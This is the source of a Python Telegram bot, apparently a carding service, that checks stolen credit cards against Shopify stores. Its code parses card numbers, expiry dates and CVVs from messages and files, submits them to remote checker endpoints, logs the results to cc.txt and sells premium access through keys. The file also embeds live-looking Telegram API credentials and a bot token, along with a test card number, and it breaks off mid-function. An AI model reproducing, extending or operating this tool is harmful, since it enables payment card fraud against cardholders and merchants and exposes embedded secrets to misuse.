from telethon import TelegramClient, events, Button
from telethon.tl.types import KeyboardButtonCallback
import requests, random, datetime, json, os, re, asyncio, time
import string
import hashlib
import aiohttp
import aiofiles
from urllib.parse import urlparse
import sys
import tempfile

# Config
API_ID = "32854707"
API_HASH = "cee3d7c26fef7a06270cecf5e192ec62"
BOT_TOKEN = "8467653542:AAF3zM_TMpsdZgP8LWcTZCPMVm6BjiT4CxE"
ADMIN_ID = [7254736651]
GROUP_ID = -1003173403820

# Files
PREMIUM_FILE = "premium.json"
FREE_FILE = "free_users.json"
SITE_FILE = "user_sites.json"
KEYS_FILE = "keys.json"
CC_FILE = "cc.txt"
BANNED_FILE = "banned_users.json"

ACTIVE_MTXT_PROCESSES = {}
MTXT_LOCKS = {}  # Add locks for thread safety
JSON_LOCKS = {}  # Locks for JSON file operations

# --- Utility Functions ---

async def create_json_file(filename):
    try:
        if not os.path.exists(filename):
            async with aiofiles.open(filename, "w") as file:
                await file.write(json.dumps({}))
    except Exception as e:
        print(f"Error creating {filename}: {str(e)}")

async def repair_json_file(filename):
    """Emergency repair for corrupted JSON with multiple objects"""
    try:
        if not os.path.exists(filename):
            return {}
            
        print(f"🔧 Repairing {filename}...")
        
        # Read raw content
        async with aiofiles.open(filename, 'r') as f:
            raw_content = await f.read()
        
        if not raw_content.strip():
            return {}
        
        # Method 1: Try to parse as single JSON
        try:
            data = json.loads(raw_content)
            print(f"✅ File {filename} is valid JSON")
            return data
        except json.JSONDecodeError as e:
            print(f"⚠️ JSON Error: {e}. Attempting repair...")
        
        # Method 2: Split by lines and find valid JSON segments
        lines = raw_content.strip().split('\n')
        json_objects = []
        current_object = []
        brace_count = 0
        
        for line in lines:
            current_object.append(line)
            brace_count += line.count('{') - line.count('}')
            
            if brace_count == 0 and current_object:
                # Potential JSON object complete
                test_json = '\n'.join(current_object)
                try:
                    obj = json.loads(test_json)
                    json_objects.append(obj)
                    current_object = []
                except:
                    # Not valid JSON, continue accumulating
                    pass
        
        # Method 3: Find the last valid JSON object (most recent data)
        if not json_objects:
            # Try reverse search for a valid JSON
            for i in range(len(lines), 0, -1):
                test_content = '\n'.join(lines[:i])
                try:
                    data = json.loads(test_content)
                    print(f"✅ Recovered JSON from first {i} lines")
                    
                    # Create backup of corrupted file
                    backup_name = f"{filename}.corrupted_backup_{int(time.time())}"
                    async with aiofiles.open(backup_name, 'w') as backup:
                        await backup.write(raw_content)
                    print(f"📁 Backup saved to {backup_name}")
                    
                    # Write repaired data
                    async with aiofiles.open(filename, 'w') as f:
                        await f.write(json.dumps(data, indent=4))
                    
                    return data
                except:
                    continue
        
        if json_objects:
            # Merge all valid JSON objects (last one wins for duplicate keys)
            merged_data = {}
            for obj in json_objects:
                if isinstance(obj, dict):
                    merged_data.update(obj)
            
            print(f"✅ Merged {len(json_objects)} JSON objects")
            
            # Backup original
            backup_name = f"{filename}.corrupted_backup_{int(time.time())}"
            async with aiofiles.open(backup_name, 'w') as backup:
                await backup.write(raw_content)
            
            # Save merged data
            async with aiofiles.open(filename, 'w') as f:
                await f.write(json.dumps(merged_data, indent=4))
            
            return merged_data
        
        # Method 4: Last resort - extract just the user_sites structure
        print("⚠️ Using aggressive repair method...")
        user_id_pattern = r'"(\d+)":\s*\[[^\]]+\]'
        matches = re.findall(user_id_pattern, raw_content)
        
        if matches:
            repaired_data = {}
            for user_id in set(matches):
                # Extract sites for this user
                pattern = f'"{user_id}":\\s*\\[[^\\]]+\\]'
                site_match = re.search(pattern, raw_content)
                if site_match:
                    try:
                        # Manually parse the array
                        array_text = site_match.group(0)
                        # Extract between [ and ]
                        start = array_text.find('[') + 1
                        end = array_text.rfind(']')
                        sites_text = array_text[start:end]
                        
                        # Parse sites
                        sites = [s.strip(' "\'') for s in sites_text.split(',')]
                        sites = [s for s in sites if s and s != '...']
                        
                        repaired_data[user_id] = sites
                    except:
                        continue
            
            if repaired_data:
                # Save backup
                backup_name = f"{filename}.corrupted_backup_{int(time.time())}"
                async with aiofiles.open(backup_name, 'w') as backup:
                    await backup.write(raw_content)
                
                # Save repaired
                async with aiofiles.open(filename, 'w') as f:
                    await f.write(json.dumps(repaired_data, indent=4))
                
                print(f"✅ Aggressively repaired {len(repaired_data)} user entries")
                return repaired_data
        
        # Final fallback - empty JSON
        print("❌ Could not repair, creating fresh file")
        backup_name = f"{filename}.corrupted_backup_{int(time.time())}"
        async with aiofiles.open(backup_name, 'w') as backup:
            await backup.write(raw_content)
        
        fresh_data = {}
        async with aiofiles.open(filename, 'w') as f:
            await f.write(json.dumps(fresh_data, indent=4))
        
        return fresh_data
        
    except Exception as e:
        print(f"❌ Repair failed: {e}")
        # Create fresh file as last resort
        try:
            async with aiofiles.open(filename, 'w') as f:
                await f.write("{}")
        except:
            pass
        return {}

async def load_json(filename):
    """Safely load JSON with automatic corruption repair"""
    # Ensure lock exists for this file
    if filename not in JSON_LOCKS:
        JSON_LOCKS[filename] = asyncio.Lock()
    
    async with JSON_LOCKS[filename]:
        try:
            if not os.path.exists(filename):
                await create_json_file(filename)
                return {}
            
            async with aiofiles.open(filename, 'r') as f:
                content = await f.read()
            
            if not content.strip():
                return {}
            
            # Try normal load first
            try:
                return json.loads(content)
            except json.JSONDecodeError:
                # Auto-repair on corruption
                print(f"🔄 Auto-repairing corrupted {filename}")
                return await repair_json_file(filename)
                
        except Exception as e:
            print(f"Error loading {filename}: {e}")
            return {}

async def save_json(filename, data):
    """Atomic JSON save to prevent corruption"""
    # Ensure lock exists for this file
    if filename not in JSON_LOCKS:
        JSON_LOCKS[filename] = asyncio.Lock()
    
    async with JSON_LOCKS[filename]:
        try:
            # Create directory if needed
            os.makedirs(os.path.dirname(os.path.abspath(filename)), exist_ok=True)
            
            # Write to temporary file first
            with tempfile.NamedTemporaryFile(mode='w', 
                                           dir=os.path.dirname(filename),
                                           delete=False,
                                           suffix='.tmp',
                                           encoding='utf-8') as tmp:
                json.dump(data, tmp, indent=4, ensure_ascii=False)
                tmp.flush()
                tmp_name = tmp.name
            
            # Atomic rename (works on both Unix and Windows)
            if os.path.exists(filename):
                os.replace(tmp_name, filename)
            else:
                os.rename(tmp_name, filename)
            
        except Exception as e:
            print(f"Error saving {filename}: {e}")
            # Clean up temp file
            try:
                if 'tmp_name' in locals() and os.path.exists(tmp_name):
                    os.remove(tmp_name)
            except:
                pass

async def initialize_files():
    for file in [PREMIUM_FILE, FREE_FILE, SITE_FILE, KEYS_FILE, BANNED_FILE]:
        await create_json_file(file)

def generate_key():
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=12))

async def is_premium_user(user_id):
    premium_users = await load_json(PREMIUM_FILE)
    user_data = premium_users.get(str(user_id))
    if not user_data: return False
    expiry_date = datetime.datetime.fromisoformat(user_data['expiry'])
    current_date = datetime.datetime.now()
    if current_date > expiry_date:
        del premium_users[str(user_id)]
        await save_json(PREMIUM_FILE, premium_users)
        return False
    return True

async def add_premium_user(user_id, days):
    premium_users = await load_json(PREMIUM_FILE)
    expiry_date = datetime.datetime.now() + datetime.timedelta(days=days)
    premium_users[str(user_id)] = {
        'expiry': expiry_date.isoformat(),
        'added_by': 'admin',
        'days': days
    }
    await save_json(PREMIUM_FILE, premium_users)

async def remove_premium_user(user_id):
    premium_users = await load_json(PREMIUM_FILE)
    if str(user_id) in premium_users:
        del premium_users[str(user_id)]
        await save_json(PREMIUM_FILE, premium_users)
        return True
    return False

async def is_banned_user(user_id):
    banned_users = await load_json(BANNED_FILE)
    return str(user_id) in banned_users

async def ban_user(user_id, banned_by):
    banned_users = await load_json(BANNED_FILE)
    banned_users[str(user_id)] = {
        'banned_at': datetime.datetime.now().isoformat(),
        'banned_by': banned_by
    }
    await save_json(BANNED_FILE, banned_users)

async def unban_user(user_id):
    banned_users = await load_json(BANNED_FILE)
    if str(user_id) in banned_users:
        del banned_users[str(user_id)]
        await save_json(BANNED_FILE, banned_users)
        return True
    return False

async def get_bin_info(card_number):
    try:
        bin_number = card_number[:6]
        timeout = aiohttp.ClientTimeout(total=10)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f"https://bins.antipublic.cc/bins/{bin_number}") as res:
                if res.status != 200: return "BIN Info Not Found", "-", "-", "-", "-", "🏳️"
                response_text = await res.text()
                try:
                    data = json.loads(response_text)
                    brand = data.get('brand', '-')
                    bin_type = data.get('type', '-')
                    level = data.get('level', '-')
                    bank = data.get('bank', '-')
                    country = data.get('country_name', '-')
                    flag = data.get('country_flag', '🏳️')
                    return brand, bin_type, level, bank, country, flag
                except json.JSONDecodeError: return "-", "-", "-", "-", "-", "🏳️"
    except Exception: return "-", "-", "-", "-", "-", "🏳️"

def normalize_card(text):
    if not text: return None
    text = text.replace('\n', ' ').replace('/', ' ')
    numbers = re.findall(r'\d+', text)
    cc = mm = yy = cvv = ''
    for part in numbers:
        if len(part) == 16: cc = part
        elif len(part) == 4 and part.startswith('20'): yy = part[2:]
        elif len(part) == 2 and int(part) <= 12 and mm == '': mm = part
        elif len(part) == 2 and not part.startswith('20') and yy == '': yy = part
        elif len(part) in [3, 4] and cvv == '': cvv = part
    if cc and mm and yy and cvv: return f"{cc}|{mm}|{yy}|{cvv}"
    return None

def extract_json_from_response(response_text):
    if not response_text: return None
    start_index = response_text.find('{')
    if start_index == -1: return None
    brace_count = 0
    end_index = -1
    for i in range(start_index, len(response_text)):
        if response_text[i] == '{': brace_count += 1
        elif response_text[i] == '}':
            brace_count -= 1
            if brace_count == 0:
                end_index = i
                break
    if end_index == -1: return None
    json_text = response_text[start_index:end_index + 1]
    try: return json.loads(json_text)
    except json.JSONDecodeError: return None

async def remove_dead_site_for_user(user_id, dead_site):
    """Remove dead site from user's database with safe JSON handling"""
    try:
        # Use the new safe load_json
        sites = await load_json(SITE_FILE)
        user_sites = sites.get(str(user_id), [])
        
        if dead_site in user_sites:
            user_sites.remove(dead_site)
            sites[str(user_id)] = user_sites
            
            # Use the new safe save_json
            await save_json(SITE_FILE, sites)
            print(f"Removed dead site {dead_site} for user {user_id}")
    except Exception as e:
        print(f"Error removing dead site: {e}")

async def check_card_random_site(card, sites, user_id=None, max_retries=3):
    """Check card on random sites with automatic retry on dead sites"""
    if not sites:
        return {"Response": "ERROR", "Price": "-", "Gateway": "-"}, -1, None
    
    original_sites = sites.copy()
    retry_count = 0
    
    while retry_count < max_retries and sites:
        selected_site = random.choice(sites)
        site_index = original_sites.index(selected_site) + 1 if selected_site in original_sites else sites.index(selected_site) + 1
        
        try:
            url = f"https://blink-op.up.railway.app/index.php?site={selected_site}&cc={card}"
            timeout = aiohttp.ClientTimeout(total=90)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                async with session.get(url) as res:
                    if res.status != 200:
                        # Site might be dead
                        if user_id:
                            await remove_dead_site_for_user(user_id, selected_site)
                        sites.remove(selected_site)
                        retry_count += 1
                        continue
                    
                    response_text = await res.text()
                    json_data = extract_json_from_response(response_text)
                    
                    if not json_data:
                        if user_id:
                            await remove_dead_site_for_user(user_id, selected_site)
                        sites.remove(selected_site)
                        retry_count += 1
                        continue
                    
                    # Check if site returned dead indicator
                    if is_site_dead(json_data.get("Response", "")):
                        if user_id:
                            await remove_dead_site_for_user(user_id, selected_site)
                        sites.remove(selected_site)
                        retry_count += 1
                        continue
                    
                    # Site is working, return result
                    return json_data, site_index, selected_site
                    
        except Exception as e:
            # Site is dead
            if user_id:
                await remove_dead_site_for_user(user_id, selected_site)
            if selected_site in sites:
                sites.remove(selected_site)
            retry_count += 1
            continue
    
    # All retries failed
    return {"Response": "ALL_SITES_DEAD", "Price": "-", "Gateway": "-"}, -1, None

async def check_card_specific_site(card, site, user_id=None):
    """Check card on specific site with dead site detection"""
    try:
        url = f"https://qt-production-f565.up.railway.app/index.php?site={site}&cc={card}"
        timeout = aiohttp.ClientTimeout(total=90)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url) as res:
                if res.status != 200:
                    # Remove dead site if user_id provided
                    if user_id:
                        await remove_dead_site_for_user(user_id, site)
                    return {"Response": f"HTTP_ERROR_{res.status}", "Price": "-", "Gateway": "-"}
                
                response_text = await res.text()
                json_data = extract_json_from_response(response_text)
                
                if not json_data:
                    if user_id:
                        await remove_dead_site_for_user(user_id, site)
                    return {"Response": "INVALID_JSON", "Price": "-", "Gateway": "-"}
                
                # Check if site is dead
                if is_site_dead(json_data.get("Response", "")):
                    if user_id:
                        await remove_dead_site_for_user(user_id, site)
                    json_data["Response"] = f"DEAD_SITE: {json_data.get('Response', '')}"
                
                return json_data
                
    except Exception as e:
        # Remove dead site if user_id provided
        if user_id:
            await remove_dead_site_for_user(user_id, site)
        return {"Response": str(e), "Price": "-", "Gateway": "-"}

def extract_card(text):
    match = re.search(r'(\d{12,16})[|\s/]*(\d{1,2})[|\s/]*(\d{2,4})[|\s/]*(\d{3,4})', text)
    if match:
        cc, mm, yy, cvv = match.groups()
        if len(yy) == 4: yy = yy[2:]
        return f"{cc}|{mm}|{yy}|{cvv}"
    return normalize_card(text)

def extract_all_cards(text):
    cards = set()
    for line in text.splitlines():
        card = extract_card(line)
        if card: cards.add(card)
    return list(cards)

async def can_use(user_id, chat):
    if await is_banned_user(user_id):
        return False, "banned"

    is_premium = await is_premium_user(user_id)
    is_private = chat.id == user_id

    if is_private:
        if is_premium:
            return True, "premium_private"
        else:
            return False, "no_access"
    else:  # In a group
        if is_premium:
            return True, "premium_group"
        else:
            return True, "group_free"

def get_cc_limit(access_type, user_id=None):
    # Check if user is admin first
    if user_id and user_id in ADMIN_ID:
        return 3000
    if access_type in ["premium_private", "premium_group"]:
        return 3000
    elif access_type == "group_free":
        return 3000
    return 0

async def save_approved_card(card, status, response, gateway, price):
    try:
        async with aiofiles.open(CC_FILE, "a", encoding="utf-8") as f:
            await f.write(f"{card} | {status} | {response} | {gateway} | {price}\n")
    except Exception as e: print(f"Error saving card to {CC_FILE}: {str(e)}")

async def pin_charged_message(event, message):
    try:
        if event.is_group: await message.pin()
    except Exception as e: print(f"Failed to pin message: {e}")

def is_valid_url_or_domain(url):
    domain = url.lower()
    if domain.startswith(('http://', 'https://')):
        try: parsed = urlparse(url)
        except: return False
        domain = parsed.netloc
    domain_pattern = r'^[a-zA-Z0-9]([a-zA-Z0-9\-]*[a-zA-Z0-9])?(\.[a-zA-Z0-9]([a-zA-Z0-9\-]*[a-zA-Z0-9])?)*\.[a-zA-Z]{2,}$'
    return bool(re.match(domain_pattern, domain))

def extract_urls_from_text(text):
    clean_urls = set()
    lines = text.split('\n')
    for line in lines:
        cleaned_line = re.sub(r'^[\s\-\+\|,\d\.\)\(\[\]]+', '', line.strip()).split(' ')[0]
        if cleaned_line and is_valid_url_or_domain(cleaned_line): clean_urls.add(cleaned_line)
    return list(clean_urls)

def is_site_dead(response_text):
    if not response_text: return True
    response_lower = response_text.lower()
    dead_indicators = [
        "receipt id is empty", "handle is empty", "product id is empty", 
        "tax amount is empty", "r4 token empty", "del ammount empty", "Invalid JSON format or missing/invalid products key", "Item is out of stock", "Token Empty", "Id empty", "r2 id empty",
        "hcaptcha detected", "clinte token", "py id empty", "tax ammount empty", "INVALID_TOKEÑ", "Bad Site",
        "delivery ammount empty", "r3 token empty",
        "payment method identifier is empty", "invalid url", 
        "error in 1st req", "error in 1 req", "cloudflare", "failed",
        "connection failed", "timed out", "access denied", "tlsv1 alert", 
        "ssl routines", "could not resolve", "domain name not found", 
        "name or service not known", "openssl ssl_connect", 
        "empty reply from server", "http_error_504", "http error", 
        "http_error_504", "gateway timeout", "internal server error",
        "service unavailable", "bad gateway"
    ]
    return any(indicator in response_lower for indicator in dead_indicators)

async def test_single_site(site, test_card="4031630422575208|01|2030|280"):
    try:
        url = f"https://rwv-production.up.railway.app/index.php?site={site}&cc={test_card}"
        timeout = aiohttp.ClientTimeout(total=90)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url) as res:
                if res.status != 200: return {"status": "dead", "response": f"HTTP {res.status}", "site": site, "price": "-"}
                response_text = await res.text()
                json_data = extract_json_from_response(response_text)
                if not json_data: return {"status": "dead", "response": "Invalid JSON", "site": site, "price": "-"}
                response_msg = json_data.get("Response", "")
                price = json_data.get("Price", "-")
                if is_site_dead(response_msg): return {"status": "dead", "response": response_msg, "site": site, "price": price}
                else: return {"status": "working", "response": response_msg, "site": site, "price": price}
    except Exception as e: return {"status": "dead", "response": str(e), "site": site, "price": "-"}

# --- URL Extraction Function ---
def extract_urls_from_content(content):
    """Extract URLs from text content using multiple patterns"""
    if not content:
        return []
    
    url_patterns = [
        r'https?://[^\s<>"\'{}|\\^`\[\]]+',  # Standard URLs
        r'www\.[^\s<>"\'{}|\\^`\[\]]+\.[a-z]{2,}',  # www URLs
        r'[a-z0-9]+(?:\.[a-z0-9]+)+\.[a-z]{2,}(?:/[^\s]*)?',  # Domain patterns
    ]
    
    all_urls = []
    
    for pattern in url_patterns:
        matches = re.findall(pattern, content, re.IGNORECASE)
        all_urls.extend(matches)
    
    # Clean and normalize URLs
    cleaned_urls = []
    for url in all_urls:
        # Clean URL
        url = url.strip()
        url = url.rstrip('.,;!?)}\'"<>')
        url = url.rstrip('/')
        
        # Skip if too short or doesn't look like URL
        if len(url) < 8 or ' ' in url:
            continue
        
        # Add https:// if missing but has www
        if url.startswith('www.'):
            url = 'https://' + url
        elif not url.startswith(('http://', 'https://')):
            url = 'https://' + url
        
        # Remove common prefixes/suffixes
        url = re.sub(r'^\[url\]', '', url, flags=re.IGNORECASE)
        url = re.sub(r'\[/url\]$', '', url, flags=re.IGNORECASE)
        url = re.sub(r'^url=', '', url, flags=re.IGNORECASE)
        
        # Final validation
        if ('.' in url and 
            '//' in url and 
            len(url) > 10 and 
            not url.endswith('.') and
            not url.endswith(',')):
            cleaned_urls.append(url)
    
    # Remove duplicates while preserving order
    seen = set()
    unique_urls = []
    for url in cleaned_urls:
        # Normalize for comparison
        norm_url = url.lower().replace('http://', 'https://')
        if norm_url not in seen:
            seen.add(norm_url)
            unique_urls.append(url)
    
    return unique_urls

# Initialize client with improved connection parameters for VPS
client = TelegramClient(
    'cc_bot', 
    API_ID, 
    API_HASH,
    connection_retries=10,
    auto_reconnect=True,
    timeout=120,
    request_retries=10,
    flood_sleep_threshold=120,
    proxy=None,  # Remove any proxy if set
    use_ipv6=False  # Force IPv4
)

def banned_user_message():
    return "🚫 **𝙔𝙤𝙪 𝘼𝙧𝙚 𝘽𝙖𝙣𝙣𝙚𝙙!**\n\n𝙔𝙤𝙪 𝙖𝙧𝙚 𝙣𝙤𝙩 𝙖𝙡𝙡𝙤𝙬𝙚𝙙 𝙩𝙤 𝙪𝙨𝙚 𝙩𝙝𝙞𝙨 𝙗𝙤𝙩.\n\n𝙁𝙤𝙧 𝙖𝙥𝙥𝙚𝙖𝙡, 𝙘𝙤𝙣𝙩𝙖𝙘𝙩 @BlinkCarder"

def access_denied_message_with_button():
    """Returns access denied message and join group button"""
    message = "🚫 **Access Denied!** This command requires premium access or group usage."
    buttons = [[Button.url("🚀 Join Group for Free Access", "https://t.me/BlinkXChat")]]
    return message, buttons

# --- Bot Command Handlers ---

@client.on(events.NewMessage(pattern=r'(?i)^[/](start|cmds?|commands?)$'))
async def start(event):
    _, access_type = await can_use(event.sender_id, event.chat)
    if access_type == "banned": return await event.reply(banned_user_message())

    text = """🚀 𝙃𝙚𝙡𝙡𝙤 𝙒𝙚𝙡𝙘𝙤𝙢𝙚 𝙏𝙤 𝙊𝙪𝙧 𝘽𝙤𝙩

Here are the available command categories.

** Shopify Self **
`/sh` ⇾ Check a single CC (auto-retry on dead sites).
`/msh` ⇾ Check multiple CCs from text.
`/mtxt` ⇾ Check CCs from a `.txt` file.

** Site Management **
`/add` <site> ⇾ Add site(s) to your DB.
`/msite` ⇾ Extract and add URLs from files/text (reply to file).
`/show` ⇾ Export all your sites to a text file.
`/rm` <site> ⇾ Remove site(s) from your DB.
`/check` ⇾ Test your saved sites (auto-remove dead).

** User Management **
`/info` ⇾ Get your user information.
`/redeem` <key> ⇾ Redeem a premium key.
"""

    if access_type in ["premium_private", "premium_group"]:
        text += f"\n💎 **Status:** Premium Access (`{get_cc_limit(access_type, event.sender_id)}` CCs)"
    else:
        text += f"\n🆓 **Status:** Group User (`{get_cc_limit(access_type, event.sender_id)}` CCs)"
    
    text += "\n\n⚠️ **𝙉𝙚𝙬 𝙁𝙚𝙖𝙩𝙪𝙧𝙚:** Automatic dead site removal & card retry!"

    await event.reply(text)

@client.on(events.NewMessage(pattern='/auth'))
async def auth_user(event):
    if event.sender_id not in ADMIN_ID: return await event.reply("🚫 𝙊𝙣𝙡𝙮 𝘼𝙙𝙢𝙞𝙣 𝘾𝙖𝙣 𝙐𝙨𝙚 𝙏𝙝𝙞𝙨 𝘾𝙤𝙢𝙢𝙖𝙣𝙙!")
    try:
        parts = event.raw_text.split()
        if len(parts) != 3: return await event.reply("𝙁𝙤𝙧𝙢𝙖𝙩: /auth {user_id} {days}")
        user_id = int(parts[1])
        days = int(parts[2])
        await add_premium_user(user_id, days)
        await event.reply(f"✅ 𝙐𝙨𝙚𝙧 {user_id} 𝙝𝙖𝙨 𝙗𝙚𝙚𝙣 𝙜𝙧𝙖𝙣𝙩𝙚𝙙 {days} 𝙙𝙖𝙮𝙨 𝙤𝙛 𝙥𝙧𝙚𝙢𝙞𝙪m 𝙖𝙘𝙘𝙚𝙨𝙨!")
        try: await client.send_message(user_id, f"🎉 𝘾𝙤𝙣𝙜𝙧𝙖𝙩𝙪𝙡𝙖𝙩𝙞𝙤𝙣𝙨!\n\n𝙔𝙤𝙪 𝙝𝙖𝙫𝙚 𝙨𝙪𝙘𝙘𝙚𝙨𝙨𝙛𝙪𝙡𝙡𝙮 𝙧𝙚𝙙𝙚𝙚𝙢𝙚𝙙 {days} 𝙙𝙖𝙮𝙨 𝙤𝙛 𝙥𝙧𝙚𝙢𝙞𝙪𝙢 𝙖𝙘𝙘𝙚𝙨𝙨!\n\n𝙔𝙤𝙪 𝙘𝙖𝙣 𝙣𝙤𝙬 𝙪𝙨𝙚 𝙩𝙝𝙚 𝙗𝙤𝙩 𝙞𝙣 𝙥𝙧𝙞𝙫𝙖𝙩𝙚 𝙘𝙝𝙖𝙩 𝙬𝙞𝙩𝙝 200 𝘾𝘾 𝙡𝙞𝙢𝙞𝙩!")
        except: pass
    except ValueError: await event.reply("❌ 𝙄𝙣𝙫𝙖𝙡𝙞𝙙 𝙪𝙨𝙚𝙧 𝙄𝘿 𝙤𝙧 𝙙𝙖𝙮𝙨!")
    except Exception as e: await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧: {e}")

@client.on(events.NewMessage(pattern='/key'))
async def generate_keys(event):
    if event.sender_id not in ADMIN_ID: return await event.reply("🚫 𝙊𝙣𝙡𝙮 𝘼𝙙𝙢𝙞𝙣 𝘾𝙖𝙣 𝙐𝙨𝙚 𝙏𝙝𝙞𝙨 𝘾𝙤𝙢𝙢𝙖𝙣𝙙!")
    try:
        parts = event.raw_text.split()
        if len(parts) != 3: return await event.reply("𝙁𝙤𝙧𝙢𝙖𝙩: /key {amount} {days}")
        amount = int(parts[1])
        days = int(parts[2])
        if amount > 10: return await event.reply("❌ 𝙈𝙖𝙭𝙞𝙢𝙪𝙢 10 𝙠𝙚𝙮𝙨 𝙖𝙩 𝙤𝙣𝙘𝙚!")
        keys_data = await load_json(KEYS_FILE)
        generated_keys = []
        for _ in range(amount):
            key = generate_key()
            keys_data[key] = {'days': days, 'created_at': datetime.datetime.now().isoformat(), 'used': False, 'used_by': None}
            generated_keys.append(key)
        await save_json(KEYS_FILE, keys_data)
        keys_text = "\n".join([f"🔑 `{key}`" for key in generated_keys])
        await event.reply(f"✅ 𝙂𝙚𝙣𝙚𝙧𝙖𝙩𝙚𝙙 {amount} 𝙠𝙚𝙮(𝙨) f𝙤𝙧 {days} 𝙙𝙖𝙮(𝙨):\n\n{keys_text}")
    except ValueError: await event.reply("❌ 𝙄𝙣𝙫𝙖𝙡𝙞𝙙 𝙖𝙢𝙤𝙪𝙣𝙩 𝙤𝙧 𝙙𝙖𝙮s!")
    except Exception as e: await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧: {e}")

@client.on(events.NewMessage(pattern='/redeem'))
async def redeem_key(event):
    if await is_banned_user(event.sender_id): return await event.reply(banned_user_message())
    try:
        parts = event.raw_text.split()
        if len(parts) != 2: return await event.reply("𝙁𝙤𝙧𝙢𝙖𝙩: /redeem {key}")
        key = parts[1].upper()
        keys_data = await load_json(KEYS_FILE)
        if key not in keys_data: return await event.reply("❌ 𝙄𝙣𝙫𝙖𝙡𝙞𝙙 𝙠𝙚𝙮!")
        if keys_data[key]['used']: return await event.reply("❌ 𝙏𝙝𝙞𝙨 𝙠𝙚𝙮 𝙝𝙖𝙨 𝙖𝙡𝙧𝙚𝙖𝙙𝙮 𝙗𝙚𝙚𝙣 𝙪𝙨𝙚𝙙!")
        if await is_premium_user(event.sender_id): return await event.reply("❌ 𝙔𝙤𝙪 𝙖𝙡𝙧𝙚𝙖𝙙𝙮 𝙝𝙖𝙫𝙚 𝙥𝙧𝙚𝙢𝙞𝙪𝙢 𝙖𝙘𝙘𝙚𝙨𝙨!")
        days = keys_data[key]['days']
        await add_premium_user(event.sender_id, days)
        keys_data[key]['used'] = True
        keys_data[key]['used_by'] = event.sender_id
        keys_data[key]['used_at'] = datetime.datetime.now().isoformat()
        await save_json(KEYS_FILE, keys_data)
        await event.reply(f"🎉 𝘾𝙤𝙣𝙜𝙧𝙖𝙩𝙪𝙡𝙖𝙩𝙞𝙤𝙣𝙨!\n\n𝙔𝙤𝙪 𝙝𝙖𝙫𝙚 𝙨𝙪𝙘𝙘𝙚𝙨𝙨𝙛𝙪𝙡𝙡𝙮 𝙧𝙚𝙙𝙚𝙚𝙢𝙚𝙙 {days} 𝙙𝙖𝙮𝙨 𝙤𝙛 𝙥𝙧𝙚𝙢𝙞𝙪𝙢 𝙖𝙘𝙘𝙚𝙨𝙩!\n\n𝙔𝙤𝙪 𝙘𝙖𝙣 𝙣𝙤𝙬 𝙪𝙨𝙚 𝙩𝙝𝙚 𝙗𝙤𝙩 𝙞𝙣 𝙥𝙧𝙞𝙫𝙖𝙩𝙚 𝙘𝙝𝙖𝙩 𝙬𝙞𝙩𝙝 200 𝘾𝘾 𝙡𝙞𝙢𝙞𝙩!")
    except Exception as e: await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧: {e}")

@client.on(events.NewMessage(pattern='/add'))
async def add_site(event):
    can_access, access_type = await can_use(event.sender_id, event.chat)
    if access_type == "banned": return await event.reply(banned_user_message())
    try:
        add_text = event.raw_text[4:].strip()
        if not add_text: return await event.reply("𝙁𝙤𝙧𝙢𝙚𝙩: /add site.com site.com")
        sites_to_add = extract_urls_from_text(add_text)
        if not sites_to_add: return await event.reply("❌ 𝙉𝙤 𝙫𝙖𝙡𝙞𝙙 𝙪𝙧𝙡𝙨/𝙙𝙤𝙢𝙖𝙞𝙣𝙨 𝙛𝙤𝙪𝙣𝙙!")
        sites = await load_json(SITE_FILE)
        user_sites = sites.get(str(event.sender_id), [])
        added_sites = []
        already_exists = []
        for site in sites_to_add:
            if site in user_sites: already_exists.append(site)
            else:
                user_sites.append(site)
                added_sites.append(site)
        sites[str(event.sender_id)] = user_sites
        await save_json(SITE_FILE, sites)
        response_parts = []
        if added_sites: response_parts.append("\n".join(f"✅ 𝙎𝙞𝙩𝙚 𝙎𝙪𝙘𝙘𝙚𝙨𝙨𝙛𝙪𝙡𝙡𝙮 𝘼𝙙𝙙𝙚𝙙: {s}" for s in added_sites))
        if already_exists: response_parts.append("\n".join(f"⚠️ 𝘼𝙡𝙧𝙚𝙖𝙙𝙮 𝙀𝙭𝙞𝙨𝙩𝙨: {s}" for s in already_exists))
        if response_parts: await event.reply("\n\n".join(response_parts))
        else: await event.reply("❌ 𝙉𝙤 𝙣𝙚𝙬 𝙨𝙞𝙩𝙚𝙨 𝙩𝙤 𝙖𝙙𝙙!")
    except Exception as e: await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧: {e}")

@client.on(events.NewMessage(pattern='/rm'))
async def remove_site(event):
    can_access, access_type = await can_use(event.sender_id, event.chat)
    if access_type == "banned": return await event.reply(banned_user_message())
    try:
        rm_text = event.raw_text[3:].strip()
        if not rm_text: return await event.reply("𝙁𝙤𝙧𝙢𝙖𝙩: /rm site.com")
        sites_to_remove = extract_urls_from_text(rm_text)
        if not sites_to_remove: return await event.reply("❌ 𝙉𝙤 𝙫𝙖𝙡𝙞𝙙 𝙪𝙧𝙡𝙨/𝙙𝙤𝙢𝙖𝙞𝙣𝙨 𝙛𝙤𝙪𝙣𝙙!")
        sites = await load_json(SITE_FILE)
        user_sites = sites.get(str(event.sender_id), [])
        removed_sites = []
        not_found_sites = []
        for site in sites_to_remove:
            if site in user_sites:
                user_sites.remove(site)
                removed_sites.append(site)
            else: not_found_sites.append(site)
        sites[str(event.sender_id)] = user_sites
        await save_json(SITE_FILE, sites)
        response_parts = []
        if removed_sites: response_parts.append("\n".join(f"✅ 𝙍𝙚𝙢𝙤𝙫𝙚𝙙: {s}" for s in removed_sites))
        if not_found_sites: response_parts.append("\n".join(f"❌ 𝙉𝙤𝙩 𝙁𝙤𝙪𝙣𝙙: {s}" for s in not_found_sites))
        if response_parts: await event.reply("\n\n".join(response_parts))
        else: await event.reply("❌ 𝙉𝙤 𝙨𝙞𝙩𝙚𝙨 𝙬𝙚𝙧𝙚 𝙧𝙚𝙢𝙤𝙫𝙚𝙙!")
    except Exception as e: await event.reply(f"❌ 𝙀𝙧𝙧𝙤𝙧: {e}")

@client.on(events.NewMessage(pattern=r'(?i)^[/]show$'))
async def show_sites(event):
